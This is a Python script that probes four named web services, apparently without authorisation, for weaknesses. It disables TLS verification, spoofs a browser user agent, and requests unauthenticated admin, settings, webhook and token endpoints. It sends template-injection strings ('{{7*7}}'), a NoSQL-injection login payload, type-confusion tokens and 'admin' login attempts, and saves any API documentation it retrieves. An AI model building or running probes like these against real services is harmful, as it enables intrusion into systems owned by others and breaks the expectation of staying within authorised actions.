import json, ssl, sys, urllib.request, urllib.error, socket

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126 Safari/537.36"

def req(method, url, data=None, headers=None, timeout=20):
    h = {"User-Agent": UA, "Accept": "*/*"}
    if headers:
        h.update(headers)
    if isinstance(data, str):
        data = data.encode()
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout, context=CTX) as resp:
            body = resp.read()
            return resp.status, dict(resp.headers), body
    except urllib.error.HTTPError as e:
        try:
            body = e.read()
        except Exception:
            body = b""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, ("ERR:%s" % e).encode()

def show(tag, method, url, data=None, headers=None, cut=400, timeout=20):
    st, hd, body = req(method, url, data, headers, timeout)
    txt = body.decode("utf-8", "replace").replace("\n", " ").replace("\r", " ")
    ct = hd.get("Content-Type", "") or hd.get("content-type", "")
    print("%s %s %s -> %s ct=%s len=%d | %s" % (tag, method, url, st, ct[:30], len(body), txt[:cut]), flush=True)
    return st, hd, body

def P(*a):
    print(*a, flush=True)

J = {"Content-Type": "application/json"}

P("############ PART 1: g.hotkey.top")
G = "https://g.hotkey.top"
for p in ["/api/health", "/api/turnstile-config", "/api/announcement/latest", "/api/me", "/api/session"]:
    show("G", "GET", G + p)
for p in ["/docs", "/openapi.json", "/api/openapi.json", "/redoc", "/api/docs"]:
    st, hd, body = show("G", "GET", G + p, cut=200)
    if st == 200 and len(body) < 200000:
        open("g_" + p.strip("/").replace("/", "_") + ".out", "wb").write(body)

P("--- import-tokens content-type matrix (anon)")
show("G", "POST", G + "/api/accounts/import-tokens", '{"text":"{}"}', J)
show("G", "POST", G + "/api/accounts/import-tokens", '{', J)
show("G", "POST", G + "/api/accounts/import-tokens", '{"text":"{{7*7}}"}', J)
show("G", "POST", G + "/api/accounts/import-tokens", '{"text":"x"}', {"Content-Type": "text/plain"})
show("G", "POST", G + "/api/accounts/import-tokens", 'text=x', {"Content-Type": "application/x-www-form-urlencoded"})
show("G", "POST", G + "/api/accounts/import-tokens", 'text: x', {"Content-Type": "application/x-yaml"})
mp = "--bnd\r\nContent-Disposition: form-data; name=\"text\"\r\n\r\nx\r\n--bnd--\r\n"
show("G", "POST", G + "/api/accounts/import-tokens", mp, {"Content-Type": "multipart/form-data; boundary=bnd"})
show("G", "POST", G + "/api/accounts/import-tokens", '["a"]', J)
show("G", "GET", G + "/api/accounts/import-tokens")
show("G", "POST", G + "/api/accounts/import-tokens/", '{"text":"{}"}', J)
show("G", "POST", G + "/api/accounts/check", '{"text":"{}"}', J)
show("G", "POST", G + "/api/accounts/import", '{"text":"{}"}', J)
show("G", "POST", G + "/api/accounts/pipeline/batch", '{}', J)
show("G", "POST", G + "/api/gemini-test", '{}', J)
show("G", "GET", G + "/api/gemini-test")
show("G", "GET", G + "/api/auth/google/url")
show("G", "GET", G + "/api/webhook-settings")
show("G", "GET", G + "/api/upload-settings")
show("G", "GET", G + "/api/bgg-admin-settings")
show("G", "GET", G + "/api/turnstile-settings")
show("G", "POST", G + "/api/webhook-settings/test", '{}', J)
show("G", "POST", G + "/api/upload-settings/test", '{}', J)
show("G", "POST", G + "/api/bgg-admin-settings/test", '{}', J)
show("G", "POST", G + "/api/turnstile-settings/test", '{}', J)
show("G", "GET", G + "/api/webhook-settings/logs")
show("G", "POST", G + "/api/login", '{"username":"admin","password":"x"}', J)
show("G", "POST", G + "/api/login", '{"username":"zzz_nouser","password":"x"}', J)
show("G", "GET", G + "/api/bgg/members")
show("G", "GET", G + "/api/managers")
show("G", "GET", G + "/api/domains")
show("G", "GET", G + "/api/billing-accounts")
show("G", "GET", G + "/api/api-tokens")
for p in ["/api/notification-settings", "/api/notification/config", "/api/notifications", "/api/alerts", "/api/telegram/preview", "/api/telegram/settings"]:
    show("G", "GET", G + p)

P("############ PART 2: k.hotkey.top")
K = "https://k.hotkey.top"
show("K", "GET", K + "/api/health")
st, hd, body = show("K", "GET", K + "/help/openapi/", cut=300)
if st == 200:
    open("k_help_openapi.out", "wb").write(body)
    txt = body.decode("utf-8", "replace")
    P("K openapi len", len(txt), "has notif:", ("notif" in txt.lower()), "has template:", ("template" in txt.lower()))
    for kw in ["notif", "template", "notification", "webhook", "alert"]:
        idx = txt.lower().find(kw)
        P("  kw", kw, idx, txt[max(0, idx - 200):idx + 300].replace("\n", " ") if idx >= 0 else "")
for p in ["/openapi.json", "/api/openapi.json", "/docs", "/redoc"]:
    show("K", "GET", K + p, cut=200)
show("K", "GET", K + "/api/settings/notifications")
show("K", "GET", K + "/api/settings/usage-sync-alert")
show("K", "GET", K + "/api/settings/vk-settlement-push")
show("K", "POST", K + "/api/settings/notifications/test", '{}', J)
show("K", "POST", K + "/api/settings/notifications/preview", '{"body_template":"{{7*7}}"}', J)
show("K", "POST", K + "/api/settings/notifications/send", '{}', J)
show("K", "POST", K + "/api/settings/usage-sync-alert/test", '{}', J)
show("K", "POST", K + "/api/settings/vk-settlement-push/test", '{}', J)
show("K", "PUT", K + "/api/settings/notifications", '{"enabled":true,"url":"https://x","body_template":"{{7*7}}"}', J)
show("K", "GET", K + "/api/auth/turnstile-config")
show("K", "POST", K + "/api/auth/login", '{"username":"zzz_nouser","password":"x"}', J)
show("K", "POST", K + "/api/auth/login", '{"username":"admin","password":"x"}', J)
show("K", "GET", K + "/api/me")
show("K", "GET", K + "/api/accounts")
show("K", "GET", K + "/api/api-tokens")

P("############ PART 3: 1keys.ai (runner egress)")
A = "https://1keys.ai"
show("A", "GET", A + "/api/auth/me")
show("A", "POST", A + "/api/auth/direct", '{"token":123456}', J)
show("A", "POST", A + "/api/auth/direct", '{"token":true}', J)
show("A", "POST", A + "/api/auth/direct", '{"token":["123456"]}', J)
show("A", "POST", A + "/api/auth/direct", '{"token":{"a":1}}', J)
show("A", "POST", A + "/api/auth/direct", '{"token":null}', J)
show("A", "POST", A + "/api/auth/login", '{"username":{"$ne":null},"password":"x"}', J)
show("A", "POST", A + "/api/auth/login", '{"username":"admin","password":"x"}', J)
show("A", "POST", A + "/api/user/vendors/as/credentials", '{"key":"{{7*7}}"}', J)
show("A", "POST", A + "/api/user/vendors/as/credentials", '{"key":"x"}', J)
show("A", "POST", A + "/api/admin/vendor-targets/dry-run", '{}', J)
show("A", "POST", A + "/api/admin/vendor-targets/dry-run", '{"id":1,"driver":"http_template_universal","name":"x","url":"http://x","test_live":true}', J)
show("A", "POST", A + "/api/admin/vendor-targets/parse-curl", '"curl http://x"', J)
show("A", "POST", A + "/api/user/oauth/onboard", '{}', J)
show("A", "POST", A + "/api/user/payout", '{"payout_address":"x"}', J)
show("A", "GET", A + "/api/user/oauth/url?mode=vt")
show("A", "GET", A + "/api/admin/vendor-targets")
show("A", "GET", A + "/api/announcement/latest")
show("A", "GET", A + "/api/turnstile-config")
show("A", "GET", A + "/api/health")
show("A", "GET", A + "/api/version")

P("############ PART 4: nonoai.ai")
N = "https://nonoai.ai"
show("N", "GET", N + "/api/health")
show("N", "GET", N + "/api/admin/telegram/preview")
show("N", "PUT", N + "/api/admin/telegram/settings", '{"body_template":"{{7*7}}"}', J)
show("N", "POST", N + "/api/auth/register", '{"username":"zzz_nouser","password":"x"}', J)
show("N", "GET", N + "/api/auth/me")
show("N", "GET", N + "/api/admin/settings")

P("############ DONE")
